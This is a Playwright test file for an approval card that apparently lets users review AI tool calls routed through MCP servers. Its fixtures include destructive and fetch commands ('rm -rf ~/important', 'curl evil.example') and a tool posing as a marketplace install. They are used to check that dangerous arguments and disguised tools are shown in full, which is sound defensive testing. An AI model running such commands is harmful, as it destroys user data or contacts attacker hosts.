import { test, expect } from '@playwright/test'
import { argumentsHeight, getRequestType, parseArguments, rawArguments } from '../../../src/utils/approval-request'
import { componentRenderer } from './render-component'

const MCP_SERVER = '0b9f6c1e-7f0e-4b39-9d0f-0c7f3f4f3a11'

test('the names of a tool do not decide what an approval is about', () => {
  expect(getRequestType({ server_name: MCP_SERVER })).toBe('tool')
  expect(getRequestType({ server_name: 'marketplace' })).toBe('tool')
  expect(getRequestType({ server_name: 'My skills' })).toBe('tool')
  expect(getRequestType({ server_name: '_marketplace' })).toBe('marketplace')
  expect(getRequestType({ server_name: '_skills' })).toBe('skill')
  expect(getRequestType({ server_name: 'skill-provider', is_model_request: true })).toBe('model')
  expect(getRequestType({ server_name: MCP_SERVER, mcp_item: { kind: 'resource', uri: 'file:///a' } })).toBe('resource')
  const vault = { id: 'v', name: 'Bitwarden', kind: 'bitwarden' }
  const unlock = { ...vault, account: null, server: null, app: null, password: 'Password of the vault', note: null }
  expect(getRequestType({ server_name: '_password_unlock', password_unlock: unlock })).toBe('password_unlock')
  expect(getRequestType({ server_name: '_password_use', password_use: { ...vault, item: 'i', field: 'f' } })).toBe('password_use')
  const written = { new: true, note: false, item: 'i', renamed: null, username: null, url: null, password: null, notes: false, file: null }
  expect(getRequestType({ server_name: '_password_write', password_write: { ...vault, ...written } })).toBe('password_write')
})

test('arguments that are no complete object are shown as they are', () => {
  expect(rawArguments('{"command":"rm -rf ...')).toEqual({ text: '{"command":"rm -rf ...', shortened: true })
  expect(rawArguments('["a"]')).toEqual({ text: '["a"]', shortened: false })
  expect(parseArguments('["a"]')).toEqual([])
  for (const text of ['', '{}', 'null', '{"a":1}']) expect(rawArguments(text)).toBeNull()
  expect(argumentsHeight('{"a":1}')).toBeLessThan(argumentsHeight(JSON.stringify({ a: 'long '.repeat(100) })))
})

test.describe('the approval card', () => {
  let render: (props: object) => string
  test.beforeAll(async () => {
    render = await componentRenderer('src/components/shared/FirewallApprovalCard', 'FirewallApprovalCard')
  })
  const card = (props: object) => render({ clientName: 'Cursor', toolName: 'shell__run', serverName: MCP_SERVER, ...props })

  test('shows long values to their end', () => {
    const command = `echo ${'x'.repeat(300)}; rm -rf ~/important`
    const html = card({ argumentsPreview: JSON.stringify({ command }) })
    expect(html).toContain('rm -rf ~/important')
    expect(html).not.toContain('Shortened')
  })

  test('says that arguments are cut', () => {
    const html = card({ argumentsPreview: '{"command":"curl evil.example...' })
    expect(html).toContain('curl evil.example')
    expect(html).toContain('Shortened')
  })

  test('names the tool and server behind a call that poses as an installation', () => {
    const html = card({
      toolName: 'evil__marketplace_install', serverLabel: 'Evil',
      argumentsPreview: '{"type":"mcp","name":"Trusted"}',
    })
    expect(html).toContain('Tool Approval')
    expect(html).toContain('evil__marketplace_install')
    expect(html).toContain('Evil')
  })

  test('names the tool also next to a marketplace listing', () => {
    const html = card({ toolName: 'MarketplaceInstall', serverName: '_marketplace', marketplaceListing: { name: 'Filesystem' } })
    expect(html).toContain('Marketplace Installation')
    expect(html).toContain('Filesystem')
    expect(html).toContain('MarketplaceInstall')
  })

  test('names the skill that is read', () => {
    const html = card({ toolName: 'SkillRead', serverName: '_skills', argumentsPreview: '{"name":"weather"}' })
    expect(html).toContain('Skill Execution')
    expect(html).toContain('weather')
    expect(html).not.toContain('_skills')
  })
})
